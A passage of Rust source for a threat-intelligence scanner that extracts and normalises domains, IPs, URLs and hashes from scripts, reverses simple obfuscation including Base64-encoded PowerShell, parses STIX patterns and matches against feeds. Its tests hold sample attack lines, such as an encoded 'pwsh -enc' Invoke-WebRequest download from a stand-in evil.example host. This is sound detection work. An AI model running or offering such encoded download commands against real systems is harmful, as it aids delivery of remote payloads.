//! Threat intelligence: what a script could reach, and what a feed says is bad. Pure, so the rules
//! can be tested without a network. A feed's text is untrusted input, like a script.
use crate::intake::{Finding, Severity};
use base64::{engine::general_purpose::STANDARD, Engine};
use serde::{Deserialize, Serialize};
use std::{
    borrow::Cow,
    collections::BTreeMap,
    net::{IpAddr, Ipv4Addr, Ipv6Addr},
};

/// A script that names more places than this is reported, not silently cut short.
pub const MAX_OBSERVABLES: usize = 5000;

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Kind {
    Sha256,
    Sha1,
    Md5,
    Domain,
    Ip,
    /// A block of addresses, such as 198.51.100.0/24. Only feeds have these.
    Range,
    Url,
}
impl Kind {
    pub const EVERY: [Self; 7] = [
        Self::Sha256,
        Self::Sha1,
        Self::Md5,
        Self::Domain,
        Self::Ip,
        Self::Range,
        Self::Url,
    ];
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Sha256 => "sha256",
            Self::Sha1 => "sha1",
            Self::Md5 => "md5",
            Self::Domain => "domain",
            Self::Ip => "ip",
            Self::Range => "range",
            Self::Url => "url",
        }
    }
    pub fn parse(name: &str) -> Option<Self> {
        Self::EVERY.into_iter().find(|k| k.as_str() == name)
    }
    pub fn is_file(self) -> bool {
        matches!(self, Self::Sha256 | Self::Sha1 | Self::Md5)
    }
}
/// Something a script could reach, and the first line that mentions it.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Observable {
    pub kind: Kind,
    pub value: String,
    pub line: Option<u32>,
}
/// An indicator that matched something in a script.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Match {
    pub feed: String,
    pub indicator: String,
    /// What the feed calls it.
    pub name: String,
    pub kind: Kind,
    /// What the feed lists.
    pub listed: String,
    /// What the script has. Different for a name under a listed domain, or an address in a range.
    pub found: String,
    pub line: Option<u32>,
}
/// One threat list a script was compared with.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ListUsed {
    pub name: String,
    pub entries: i64,
    /// When it last changed or was confirmed, as Unix seconds. Never, if it hadn't loaded.
    pub updated: Option<i64>,
}
/// Somewhere a script mentions.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Mentioned {
    pub value: String,
    pub line: Option<u32>,
}
/// What a script was compared with, and what that found. Kept with the script, because lists change.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Compared {
    pub lists: Vec<ListUsed>,
    /// How many domains, addresses and links it mentions, and the first few of them.
    pub mentions: usize,
    pub shown: Vec<Mentioned>,
    pub matches: Vec<Match>,
}
impl Compared {
    /// The lists that had something to compare with.
    pub fn loaded(&self) -> impl Iterator<Item = &ListUsed> {
        self.lists.iter().filter(|l| l.updated.is_some())
    }
}
/// What to do about a script that names a listed address. A listed file is always blocked.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum OnMatch {
    #[default]
    Block,
    Review,
}
impl Match {
    pub fn finding(&self, on_match: OnMatch) -> Finding {
        let about = if self.name.is_empty() {
            String::new()
        } else {
            format!(" as \u{201c}{}\u{201d}", self.name)
        };
        let (severity, detail) = if self.kind.is_file() {
            (
                Severity::High,
                format!("This file is on the {} threat list{about}", self.feed),
            )
        } else {
            // Only an exact match is certain enough to block. A name under a listed domain might
            // belong to someone else.
            let severity = match on_match {
                OnMatch::Block if self.kind != Kind::Domain || self.listed == self.found => {
                    Severity::High
                }
                _ => Severity::Medium,
            };
            let under = if self.listed == self.found {
                String::new()
            } else {
                format!(" ({})", self.listed)
            };
            (
                severity,
                format!(
                    "Mentions {}, which is on the {} threat list{under}{about}",
                    self.found, self.feed
                ),
            )
        };
        Finding {
            rule: "threat-list".into(),
            severity,
            detail: detail.chars().take(300).collect(),
            line: self.line,
        }
    }
}

/// Puts a value in the one form both sides are compared in. `None` if it isn't what it claims.
pub fn normalise(kind: Kind, value: &str) -> Option<String> {
    let value = value.trim();
    if value.is_empty() || value.len() > 2048 {
        return None;
    }
    let hex = |length: usize| {
        (value.len() == length && value.bytes().all(|b| b.is_ascii_hexdigit()))
            .then(|| value.to_ascii_lowercase())
    };
    match kind {
        Kind::Sha256 => hex(64),
        Kind::Sha1 => hex(40),
        Kind::Md5 => hex(32),
        Kind::Domain => domain(value),
        Kind::Ip => {
            let (address, prefix) = value.split_once('/').unwrap_or((value, ""));
            let address: IpAddr = address.parse().ok()?;
            let whole = if address.is_ipv4() { "32" } else { "128" };
            (prefix.is_empty() || prefix == whole)
                .then_some(address)
                .filter(public)
                // ::ffff:203.0.113.9 is the same computer as 203.0.113.9.
                .map(|a| a.to_canonical().to_string())
        }
        Kind::Range => {
            let (address, prefix) = value.split_once('/')?;
            if !prefix.bytes().all(|b| b.is_ascii_digit()) {
                return None;
            }
            let address: IpAddr = address.parse().ok()?;
            let prefix: u8 = prefix.parse().ok()?;
            // Anything wider would match half the internet.
            let (least, most) = if address.is_ipv4() {
                (12, 31)
            } else {
                (32, 127)
            };
            ((least..=most).contains(&prefix) && public_range(address, prefix))
                .then(|| format!("{}/{prefix}", network(address, prefix)))
        }
        Kind::Url => url(value),
    }
}
fn network(address: IpAddr, prefix: u8) -> IpAddr {
    match address {
        IpAddr::V4(a) => {
            Ipv4Addr::from(u32::from(a) & (u32::MAX << (32 - u32::from(prefix)))).into()
        }
        IpAddr::V6(a) => {
            Ipv6Addr::from(u128::from(a) & (u128::MAX << (128 - u32::from(prefix)))).into()
        }
    }
}
/// Whether an address is inside a listed range.
pub fn within(range: &str, address: &str) -> bool {
    let (Some((start, prefix)), Ok(address)) = (range.split_once('/'), address.parse::<IpAddr>())
    else {
        return false;
    };
    let (Ok(start), Ok(prefix)) = (start.parse::<IpAddr>(), prefix.parse::<u8>()) else {
        return false;
    };
    let widest = if start.is_ipv4() { 32 } else { 128 };
    start.is_ipv4() == address.is_ipv4()
        && (1..=widest).contains(&prefix)
        && network(address, prefix) == network(start, prefix)
}
/// Addresses that mean the same thing to everyone. A feed that lists a private one is a mistake.
fn public(address: &IpAddr) -> bool {
    match address {
        IpAddr::V4(a) => {
            let [first, second, ..] = a.octets();
            !(a.is_private()
                || a.is_loopback()
                || a.is_link_local()
                || a.is_broadcast()
                || a.is_multicast()
                || first == 0
                || first >= 240
                || first == 100 && (64..128).contains(&second))
        }
        IpAddr::V6(a) => {
            if let Some(v4) = a.to_ipv4_mapped() {
                return public(&IpAddr::V4(v4));
            }
            let segments = a.segments();
            let first = segments[0];
            !(a.is_loopback()
                || a.is_unspecified()
                || a.is_multicast()
                || segments[..6] == [0; 6]
                || first & 0xfe00 == 0xfc00
                || first & 0xffc0 == 0xfe80)
        }
    }
}
/// A CIDR range is only accepted if none of it overlaps private, loopback or reserved space.
fn public_range(address: IpAddr, prefix: u8) -> bool {
    match address {
        IpAddr::V4(a) => {
            let mask = u32::MAX << (32 - u32::from(prefix));
            let start = u32::from(a) & mask;
            let end = start | !mask;
            let reserved = [
                (Ipv4Addr::new(0, 0, 0, 0), 8_u32),
                (Ipv4Addr::new(10, 0, 0, 0), 8),
                (Ipv4Addr::new(100, 64, 0, 0), 10),
                (Ipv4Addr::new(127, 0, 0, 0), 8),
                (Ipv4Addr::new(169, 254, 0, 0), 16),
                (Ipv4Addr::new(172, 16, 0, 0), 12),
                (Ipv4Addr::new(192, 168, 0, 0), 16),
                (Ipv4Addr::new(224, 0, 0, 0), 3),
            ];
            reserved.into_iter().all(|(net, bits)| {
                let rmask = u32::MAX << (32 - bits);
                let rstart = u32::from(net) & rmask;
                let rend = rstart | !rmask;
                end < rstart || start > rend
            })
        }
        IpAddr::V6(a) => {
            let mask = u128::MAX << (128 - u32::from(prefix));
            let start = u128::from(a) & mask;
            let end = start | !mask;
            if prefix >= 108 {
                if let (Some(v4_start), Some(v4_end)) = (
                    Ipv6Addr::from(start).to_ipv4_mapped(),
                    Ipv6Addr::from(end).to_ipv4_mapped(),
                ) {
                    return public_range(IpAddr::V4(v4_start), prefix - 96)
                        && public(&IpAddr::V4(v4_end));
                }
            }
            let reserved: [(u128, u128); 5] = [
                // ::/96 (unspecified, loopback, deprecated IPv4-compatible)
                (0, u128::from(u32::MAX)),
                // ::ffff:0:0/96 (IPv4-mapped; ranges wholly inside it are handled above)
                (0xffff_0000_0000, 0xffff_ffff_ffff),
                // fc00::/7 (unique local)
                (
                    u128::from(Ipv6Addr::new(0xfc00, 0, 0, 0, 0, 0, 0, 0)),
                    u128::from(Ipv6Addr::new(
                        0xfdff, 0xffff, 0xffff, 0xffff, 0xffff, 0xffff, 0xffff, 0xffff,
                    )),
                ),
                // fe80::/10 (link-local)
                (
                    u128::from(Ipv6Addr::new(0xfe80, 0, 0, 0, 0, 0, 0, 0)),
                    u128::from(Ipv6Addr::new(
                        0xfebf, 0xffff, 0xffff, 0xffff, 0xffff, 0xffff, 0xffff, 0xffff,
                    )),
                ),
                // ff00::/8 (multicast)
                (
                    u128::from(Ipv6Addr::new(0xff00, 0, 0, 0, 0, 0, 0, 0)),
                    u128::MAX,
                ),
            ];
            reserved
                .into_iter()
                .all(|(rstart, rend)| end < rstart || start > rend)
        }
    }
}
fn domain(value: &str) -> Option<String> {
    let value = value.trim_end_matches('.').to_ascii_lowercase();
    let labels: Vec<_> = value.split('.').collect();
    let last = labels.last()?;
    (labels.len() >= 2
        && value.len() <= 253
        && labels.iter().all(|l| {
            (1..=63).contains(&l.len())
                && !l.starts_with('-')
                && !l.ends_with('-')
                && l.bytes()
                    .all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_')
        })
        && (2..=63).contains(&last.len())
        && (last.bytes().all(|b| b.is_ascii_alphabetic()) || last.starts_with("xn--")))
    .then_some(value)
}
fn url(value: &str) -> Option<String> {
    if value.chars().any(|c| c.is_whitespace() || c.is_control()) {
        return None;
    }
    let (scheme, rest) = value.split_once("://")?;
    let scheme = scheme.to_ascii_lowercase();
    if !matches!(scheme.as_str(), "http" | "https" | "ftp") {
        return None;
    }
    let end = rest.find(['/', '?', '#']).unwrap_or(rest.len());
    let (authority, path) = rest.split_at(end);
    let authority = authority.rsplit('@').next()?.to_ascii_lowercase();
    let (name, port) = if let Some(after_open) = authority.strip_prefix('[') {
        let (ip, rest) = after_open.split_once(']')?;
        let ip: Ipv6Addr = ip.parse().ok()?;
        let port = match rest {
            "" => None,
            r => Some(r.strip_prefix(':')?),
        };
        (format!("[{ip}]"), port)
    } else if let Some((name, port)) = authority.rsplit_once(':') {
        (name.trim_end_matches('.').to_string(), Some(port))
    } else {
        (authority.trim_end_matches('.').to_string(), None)
    };
    if name.is_empty() {
        return None;
    }
    let port = match port {
        None | Some("") => None,
        Some(p)
            if p.bytes().all(|b| b.is_ascii_digit()) && p.parse::<u16>().is_ok_and(|n| n > 0) =>
        {
            match (scheme.as_str(), p) {
                ("http", "80") | ("https", "443") => None,
                _ => Some(p),
            }
        }
        Some(_) => return None,
    };
    let host = match port {
        Some(p) => format!("{name}:{p}"),
        None => name,
    };
    let path = path.split('#').next().unwrap_or_default();
    let path = if path == "/" { "" } else { path };
    Some(format!("{scheme}://{host}{path}"))
}
/// The domains above this one that a feed might list: "c2.evil.example" gives "evil.example".
pub fn parents(domain: &str) -> impl Iterator<Item = &str> {
    let dots = domain.matches('.').count();
    domain
        .match_indices('.')
        .take(dots.saturating_sub(1))
        .map(|(at, _)| &domain[at + 1..])
}

/// Everything in a script that a feed could list, each once. The second value is true if there were
/// too many to keep.
pub fn observables(text: &str) -> (Vec<Observable>, bool) {
    let mut found: BTreeMap<(Kind, String), Option<u32>> = BTreeMap::new();
    let mut too_many = false;
    for (at, line) in text.lines().enumerate() {
        if too_many && found.len() >= MAX_OBSERVABLES {
            break;
        }
        let at = u32::try_from(at + 1).ok();
        let full = std::cell::Cell::new(false);
        let mut keep = |kind, value: Option<String>| -> bool {
            if too_many && found.len() >= MAX_OBSERVABLES {
                return false;
            }
            let Some(value) = value else { return true };
            if found.len() >= MAX_OBSERVABLES {
                if !found.contains_key(&(kind, value)) {
                    too_many = true;
                    full.set(true);
                    return false;
                }
            } else {
                found.entry((kind, value)).or_insert(at);
            }
            true
        };
        let mut crowded = search(&joined(line), &mut keep);
        // A line crowded with addresses can still hide one more.
        if !full.get() {
            for hidden in decoded(line) {
                for line in hidden.lines() {
                    crowded |= search(&joined(line), &mut keep);
                    if crowded {
                        break;
                    }
                }
                if crowded {
                    break;
                }
            }
        }
        too_many |= crowded;
    }
    let list = found
        .into_iter()
        .map(|((kind, value), line)| Observable { kind, value, line })
        .collect();
    (list, too_many)
}
/// Undoes the simplest ways to hide an address: 'ev'+'il.example', evil[.]example and hxxp://.
fn joined(line: &str) -> Cow<'_, str> {
    let mut cur: Cow<'_, str> = if line.contains(['\'', '"']) {
        let mut out = String::new();
        let mut changed = false;
        let mut rest = line;
        let mut scanned = 0usize;
        while let Some(at) = rest.find(['\'', '"']) {
            let quote = rest.as_bytes()[at];
            let after = rest[at + 1..].trim_start();
            let next = after
                .strip_prefix(['+', '&'])
                .map(str::trim_start)
                .filter(|n| n.as_bytes().first() == Some(&quote));
            match next {
                Some(next) => {
                    if !changed {
                        out.reserve(line.len());
                        out.push_str(&line[..scanned]);
                        changed = true;
                    }
                    out.push_str(&rest[..at]);
                    rest = &next[1..];
                }
                None => {
                    if changed {
                        out.push_str(&rest[..=at]);
                    } else {
                        scanned += at + 1;
                    }
                    rest = &rest[at + 1..];
                }
            }
        }
        if changed {
            out.push_str(rest);
            Cow::Owned(out)
        } else {
            Cow::Borrowed(line)
        }
    } else {
        Cow::Borrowed(line)
    };
    if cur.contains("[.]") {
        cur = Cow::Owned(cur.replace("[.]", "."));
    }
    if cur.contains("(.)") {
        cur = Cow::Owned(cur.replace("(.)", "."));
    }
    match refang_scheme(&cur) {
        Cow::Borrowed(_) => cur,
        Cow::Owned(refanged) => Cow::Owned(refanged),
    }
}
/// Turns defanged `hxxp://` / `hxxps://` (in any case) back into `http://` / `https://`.
fn refang_scheme(text: &str) -> Cow<'_, str> {
    if !text
        .as_bytes()
        .windows(4)
        .any(|w| w.eq_ignore_ascii_case(b"hxxp"))
    {
        return Cow::Borrowed(text);
    }
    let lower = text.to_ascii_lowercase();
    let mut out = String::with_capacity(text.len());
    let mut last = 0;
    let bytes = lower.as_bytes();
    let mut i = 0;
    let mut changed = false;
    while i + 4 <= bytes.len() {
        if &bytes[i..i + 4] == b"hxxp"
            && (bytes[i + 4..].starts_with(b"://") || bytes[i + 4..].starts_with(b"s://"))
        {
            out.push_str(&text[last..i]);
            out.push_str("http");
            i += 4;
            last = i;
            changed = true;
        } else {
            i += 1;
        }
    }
    if !changed {
        return Cow::Borrowed(text);
    }
    out.push_str(&text[last..]);
    Cow::Owned(out)
}
/// Text hidden as Base64, read both ways PowerShell writes it.
fn decoded(line: &str) -> impl Iterator<Item = String> + '_ {
    line.split(|c: char| !(c.is_ascii_alphanumeric() || matches!(c, '+' | '/' | '=')))
        .filter(|word| word.len() >= 16)
        .filter_map(|word| STANDARD.decode(word).ok())
        .filter_map(|bytes| {
            let wide = bytes.len() >= 4 && bytes.iter().skip(1).step_by(2).all(|b| *b == 0);
            if wide {
                let units: Vec<_> = bytes
                    .as_chunks::<2>()
                    .0
                    .iter()
                    .map(|b| u16::from_le_bytes(*b))
                    .collect();
                String::from_utf16(&units).ok()
            } else {
                String::from_utf8(bytes).ok()
            }
        })
}
/// Returns true if the line has more web addresses than anyone would write, or the caller hit cap.
fn search(line: &str, keep: &mut impl FnMut(Kind, Option<String>) -> bool) -> bool {
    let mut left = MAX_OBSERVABLES;
    if line.contains("://") {
        let lower = line.to_ascii_lowercase();
        for scheme in ["http://", "https://", "ftp://"] {
            for (at, _) in lower.match_indices(scheme) {
                if left == 0 {
                    break;
                }
                left -= 1;
                // Longer than any address we'd compare. Without a limit, a huge line of nothing but
                // "http://" would be read again from every one of them.
                let mut limit = line.len().min(at + 2100);
                while !line.is_char_boundary(limit) {
                    limit -= 1;
                }
                let rest = &line[at..limit];
                let end = rest
                    .find(|c: char| {
                        c.is_whitespace() || c.is_control() || "\"'`<>(){}|\\^,;".contains(c)
                    })
                    .unwrap_or(rest.len());
                if !keep(
                    Kind::Url,
                    normalise(Kind::Url, rest[..end].trim_end_matches('.')),
                ) {
                    return true;
                }
            }
        }
    }
    let word = |c: char| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '_');
    for token in line.split(|c| !word(c)) {
        let token = token.trim_matches(|c| matches!(c, '.' | '-' | '_'));
        if !token.contains('.') {
            continue;
        }
        let more = if token.parse::<Ipv4Addr>().is_ok() {
            keep(Kind::Ip, normalise(Kind::Ip, token))
        } else {
            keep(Kind::Domain, normalise(Kind::Domain, token))
        };
        if !more {
            return true;
        }
    }
    for token in line.split(|c: char| !(c.is_ascii_hexdigit() || c == ':')) {
        if token.matches(':').count() >= 2
            && token.len() >= 6
            && token.parse::<Ipv6Addr>().is_ok()
            && !keep(Kind::Ip, normalise(Kind::Ip, token))
        {
            return true;
        }
    }
    left == 0
}

#[derive(Debug, Clone, PartialEq)]
enum Token {
    Word(String),
    Text(String),
    Mark(char),
}
fn tokens(pattern: &str) -> Option<Vec<Token>> {
    let mut out = vec![];
    let mut chars = pattern.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            c if c.is_whitespace() => {}
            '\'' => {
                let mut text = String::new();
                loop {
                    match chars.next()? {
                        '\\' => text.push(chars.next()?),
                        '\'' => break,
                        other => text.push(other),
                    }
                }
                // file:hashes.'SHA-256' is one path, not a path and a value.
                match out.last_mut() {
                    Some(Token::Word(path)) if path.ends_with('.') => path.push_str(&text),
                    _ => out.push(Token::Text(text)),
                }
            }
            '[' | ']' | '(' | ')' | ',' | '=' | '!' | '<' | '>' => out.push(Token::Mark(c)),
            c => {
                let mut word = String::from(c);
                while let Some(next) =
                    chars.next_if(|n| !n.is_whitespace() && !"'[](),=!<>".contains(*n))
                {
                    word.push(next);
                }
                out.push(Token::Word(word));
            }
        }
        if out.len() > 20_000 {
            return None;
        }
    }
    Some(out)
}
fn path_kind(path: &str) -> Option<Kind> {
    let path = path.to_ascii_lowercase().replace(['"', '-'], "");
    Some(match path.as_str() {
        "file:hashes.sha256" => Kind::Sha256,
        "file:hashes.sha1" => Kind::Sha1,
        "file:hashes.md5" => Kind::Md5,
        "domainname:value" => Kind::Domain,
        "ipv4addr:value" | "ipv6addr:value" | "networktraffic:dst_ref.value" => Kind::Ip,
        "url:value" => Kind::Url,
        _ => return None,
    })
}
/// What a STIX pattern says is bad on its own. "This address AND that port" isn't, so a pattern that
/// needs several things to be true together gives nothing, instead of too much.
pub fn pattern(pattern: &str) -> Vec<(Kind, String)> {
    let Some(tokens) = tokens(pattern) else {
        return vec![];
    };
    let mut out = vec![];
    let mut at = 0;
    while at < tokens.len() {
        match &tokens[at] {
            Token::Mark('[') => {
                let Some(end) = tokens[at..].iter().position(|t| *t == Token::Mark(']')) else {
                    return vec![];
                };
                out.extend(alternatives(&tokens[at + 1..at + end]));
                at += end + 1;
            }
            Token::Word(word) if word.eq_ignore_ascii_case("or") => at += 1,
            Token::Mark('(' | ')') => at += 1,
            // AND, FOLLOWEDBY, WITHIN, REPEATS and START all need more than one sighting.
            _ => return vec![],
        }
    }
    out.sort();
    out.dedup();
    out
}
fn alternatives(tokens: &[Token]) -> Vec<(Kind, String)> {
    let together = |t: &Token| {
        matches!(t, Token::Word(w) if w.eq_ignore_ascii_case("and") || w.eq_ignore_ascii_case("not"))
            || matches!(t, Token::Mark('!' | '<' | '>'))
    };
    if tokens.iter().any(together) {
        return vec![];
    }
    let mut out = vec![];
    for part in tokens.split(|t| matches!(t, Token::Word(w) if w.eq_ignore_ascii_case("or"))) {
        let part: Vec<_> = part
            .iter()
            .filter(|t| !matches!(t, Token::Mark('(' | ')' | ',')))
            .collect();
        let (path, values) = match part.as_slice() {
            [Token::Word(path), Token::Mark('='), Token::Text(value)] => (path, vec![value]),
            [Token::Word(path), Token::Word(word), values @ ..]
                if word.eq_ignore_ascii_case("in")
                    && values.iter().all(|v| matches!(v, Token::Text(_))) =>
            {
                let values = values.iter().filter_map(|v| match v {
                    Token::Text(v) => Some(v),
                    _ => None,
                });
                (path, values.collect())
            }
            _ => continue,
        };
        let Some(kind) = path_kind(path) else {
            continue;
        };
        for value in values {
            let single = normalise(kind, value).map(|v| (kind, v));
            let range = || {
                (kind == Kind::Ip)
                    .then(|| normalise(Kind::Range, value).map(|v| (Kind::Range, v)))
                    .flatten()
            };
            out.extend(single.or_else(range));
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    fn found(text: &str) -> Vec<(Kind, String, u32)> {
        observables(text)
            .0
            .into_iter()
            .map(|o| (o.kind, o.value, o.line.unwrap()))
            .collect()
    }
    fn has(text: &str, kind: Kind, value: &str) -> bool {
        found(text).iter().any(|(k, v, _)| *k == kind && v == value)
    }
    #[test]
    fn finds_places_a_script_could_reach_and_the_line() {
        let text = "$u = 'https://C2.Evil.example:443/a/B?x=1'\n# nothing\nTest-Connection 203.0.113.9\nping 2001:db8::5";
        let all = found(text);
        assert!(all.contains(&(Kind::Url, "https://c2.evil.example/a/B?x=1".into(), 1)));
        assert!(all.contains(&(Kind::Domain, "c2.evil.example".into(), 1)));
        assert!(all.contains(&(Kind::Ip, "203.0.113.9".into(), 3)));
        assert!(all.contains(&(Kind::Ip, "2001:db8::5".into(), 4)));
    }
    #[test]
    fn sees_through_simple_hiding() {
        assert!(has(
            "$d = 'ev' + 'il.exam' + 'ple'",
            Kind::Domain,
            "evil.example"
        ));
        assert!(has(
            "# hxxps://evil[.]example/x",
            Kind::Url,
            "https://evil.example/x"
        ));
        assert!(has(
            "# HXXPS://evil[.]example/y",
            Kind::Url,
            "https://evil.example/y"
        ));
        let plain = STANDARD.encode("iwr https://evil.example/a");
        assert!(has(
            &format!("$x = \"{plain}\""),
            Kind::Domain,
            "evil.example"
        ));
        let wide: Vec<u8> = "iwr https://evil.example/b"
            .encode_utf16()
            .flat_map(u16::to_le_bytes)
            .collect();
        let wide = STANDARD.encode(wide);
        assert!(has(
            &format!("pwsh -enc {wide}"),
            Kind::Url,
            "https://evil.example/b"
        ));
    }
    #[test]
    fn ignores_what_everyone_has() {
        for text in [
            "127.0.0.1",
            "10.1.2.3",
            "192.168.0.4",
            "169.254.1.1",
            "0.0.0.0",
            "fe80::1",
            "::ffff:127.0.0.1",
            "::ffff:10.0.0.1",
            "::ffff:192.168.1.5",
            "::ffff:169.254.169.254",
            "::10.0.0.1",
            "1.2.3",
            "$a.b = 1.5",
        ] {
            assert!(!found(text).iter().any(|(k, ..)| *k == Kind::Ip), "{text}");
        }
        for private_range in [
            "192.160.0.0/12",
            "169.240.0.0/12",
            "::ffff:10.0.0.0/104",
            "::ffff:0:0/96",
            "::ffff:198.51.100.0/97",
            "fc00::/32",
        ] {
            assert_eq!(
                normalise(Kind::Range, private_range),
                None,
                "{private_range}"
            );
        }
        assert_eq!(
            normalise(Kind::Ip, "::ffff:203.0.113.9"),
            Some("203.0.113.9".into())
        );
        assert_eq!(
            normalise(Kind::Range, "::ffff:198.51.100.7/120"),
            Some("::ffff:198.51.100.0/120".into())
        );
    }
    #[test]
    fn url_normalisation_rejects_malformed_and_strips_trailing_host_dot() {
        for bad in [
            "https://@:/",
            "https://:/path",
            "https://./path",
            "https://evil.example/a b",
            "https://evil.example:99999/a",
            "https://evil.example:0/a",
            "https://evil.example:+443/a",
            "https://evil.example:abc/a",
            "https://[not-an-ip]/a",
        ] {
            assert_eq!(normalise(Kind::Url, bad), None, "{bad}");
        }
        assert_eq!(
            normalise(Kind::Url, "https://Evil.Example.:443/a"),
            Some("https://evil.example/a".into())
        );
        assert_eq!(
            normalise(Kind::Url, "https://[2001:db8::0001]:443/"),
            Some("https://[2001:db8::1]".into())
        );
        assert_eq!(
            normalise(Kind::Url, "http://[2001:db8::1]:8080/x"),
            Some("http://[2001:db8::1]:8080/x".into())
        );
    }
    #[test]
    fn observable_flood_and_plain_lines_stay_fast() {
        // Plain quoted lines take the zero-allocation Cow::Borrowed fast path.
        assert!(matches!(joined("$x = \"plain string\""), Cow::Borrowed(_)));
        assert!(matches!(joined("$x = 'ev' + 'il.example'"), Cow::Owned(_)));
        assert_eq!(joined("$x = 'ev' + 'il.example'"), "$x = 'evil.example'");
        assert_eq!(joined("''+'a'"), "'a'");

        // Both multi-line and single-line floods stop as soon as MAX_OBSERVABLES is exceeded.
        let multiline: String = (0..50_000).map(|i| format!("host{i}.example\n")).collect();
        let single_line: String = (0..50_000).map(|i| format!("host{i}.example ")).collect();
        let started = std::time::Instant::now();
        let (obs1, too_many1) = observables(&multiline);
        let (obs2, too_many2) = observables(&single_line);
        assert!(started.elapsed().as_secs() < 2, "{:?}", started.elapsed());
        assert_eq!(obs1.len(), MAX_OBSERVABLES);
        assert_eq!(obs2.len(), MAX_OBSERVABLES);
        assert!(too_many1 && too_many2);
    }
    #[test]
    fn says_when_there_are_too_many() {
        let text: String = (0..MAX_OBSERVABLES + 5)
            .map(|i| format!("h{i}.example\n"))
            .collect();
        let (all, too_many) = observables(&text);
        assert_eq!(all.len(), MAX_OBSERVABLES);
        assert!(too_many && !observables("a.example").1);
    }
    #[test]
    fn a_hostile_line_is_still_quick() {
        let start = std::time::Instant::now();
        for text in ["http://", "'+'", "a.", "::", "\"", "QUFB"] {
            observables(&text.repeat(4_000_000 / text.len()));
        }
        assert!(start.elapsed().as_secs() < 30, "{:?}", start.elapsed());
    }
    #[test]
    fn odd_text_never_panics() {
        for text in [
            "é.example 'ü'+'x'",
            "http://",
            "https://@:/",
            "'",
            "\"+\"",
            "::::::",
            "http://é/ü'",
            "[.]",
            "\u{0}http://a\u{0}",
        ] {
            observables(text);
            pattern(text);
        }
    }
    #[test]
    fn reads_the_patterns_feeds_really_use() {
        let sha = "A".repeat(64);
        let hash = format!(
            "[file:hashes.'SHA-256' = '{sha}' OR file:hashes.MD5 = '{}']",
            "b".repeat(32)
        );
        assert_eq!(
            pattern(&hash),
            [(Kind::Sha256, "a".repeat(64)), (Kind::Md5, "b".repeat(32))]
        );
        assert_eq!(
            pattern("[domain-name:value = 'Evil.Example.']"),
            [(Kind::Domain, "evil.example".into())]
        );
        assert_eq!(
            pattern(
                "[ipv4-addr:value = '198.51.100.7/32'] OR [url:value = 'http://Evil.example:80/']"
            ),
            [
                (Kind::Ip, "198.51.100.7".into()),
                (Kind::Url, "http://evil.example".into())
            ]
        );
        assert_eq!(
            pattern("[ipv4-addr:value IN ('198.51.100.9', '198.51.100.77/24')]"),
            [
                (Kind::Ip, "198.51.100.9".into()),
                (Kind::Range, "198.51.100.0/24".into())
            ]
        );
        // Another alternative we can't use doesn't spoil the one we can.
        assert_eq!(
            pattern("[file:name = 'x.exe' OR domain-name:value = 'evil.example']"),
            [(Kind::Domain, "evil.example".into())]
        );
    }
    #[test]
    fn a_pattern_that_needs_more_than_one_thing_gives_nothing() {
        for text in [
            "[domain-name:value = 'evil.example' AND network-traffic:dst_port = 443]",
            "[domain-name:value = 'a.example'] AND [ipv4-addr:value = '198.51.100.7']",
            "[domain-name:value = 'a.example'] FOLLOWEDBY [domain-name:value = 'b.example']",
            "[domain-name:value = 'a.example'] REPEATS 5 TIMES",
            "[domain-name:value != 'good.example']",
            "[NOT domain-name:value = 'good.example']",
            "[domain-name:value LIKE '%.example']",
            "[domain-name:value = 'a.example'",
            "[ipv4-addr:value = '10.0.0.1']",
            "[ipv4-addr:value = '0.0.0.0/0']",
            "domain-name:value = 'a.example'",
            "",
        ] {
            assert_eq!(pattern(text), [], "{text}");
        }
    }
    #[test]
    fn ranges_and_parent_domains() {
        assert!(within("198.51.100.0/24", "198.51.100.200"));
        assert!(!within("198.51.100.0/24", "198.51.101.1"));
        assert!(!within("198.51.100.0/24", "2001:db8::1") && !within("nonsense", "1.1.1.1"));
        assert!(within("2001:db8::/32", "2001:db8:1::9"));
        let up: Vec<_> = parents("a.b.evil.example").collect();
        assert_eq!(up, ["b.evil.example", "evil.example"]);
        assert_eq!(parents("evil.example").count(), 0);
    }
    #[test]
    fn a_match_says_who_lists_it_and_how_sure_we_are() {
        let mut m = Match {
            feed: "Example Feed".into(),
            indicator: "indicator--1".into(),
            name: "Loader C2".into(),
            kind: Kind::Domain,
            listed: "evil.example".into(),
            found: "evil.example".into(),
            line: Some(3),
        };
        let exact = m.finding(OnMatch::Block);
        assert_eq!((exact.severity, exact.line), (Severity::High, Some(3)));
        assert_eq!(exact.detail, "Mentions evil.example, which is on the Example Feed threat list as \u{201c}Loader C2\u{201d}");
        assert_eq!(m.finding(OnMatch::Review).severity, Severity::Medium);
        m.found = "cdn.evil.example".into();
        assert_eq!(m.finding(OnMatch::Block).severity, Severity::Medium);
        m.kind = Kind::Sha256;
        assert_eq!(m.finding(OnMatch::Review).severity, Severity::High);
    }
    #[test]
    fn normalisation_idempotency_cidr_and_random_inputs_invariants() {
        let samples = [
            (Kind::Domain, "SUB.Evil.Example."),
            (Kind::Url, "HTTPS://Evil.Example.:443/Path?q=1"),
            (Kind::Url, "http://[2001:db8::0001]:80/a"),
            (Kind::Ip, "203.0.113.42/32"),
            (Kind::Ip, "2001:0db8:0000::0001/128"),
            (Kind::Range, "198.51.100.77/24"),
            (Kind::Range, "2001:db8:abcd::5/48"),
            (Kind::Sha256, &"A".repeat(64)),
            (Kind::Sha1, &"B".repeat(40)),
            (Kind::Md5, &"C".repeat(32)),
        ];
        for (kind, raw) in samples {
            let once = normalise(kind, raw).unwrap_or_else(|| panic!("expected valid {raw}"));
            let twice = normalise(kind, &once).unwrap();
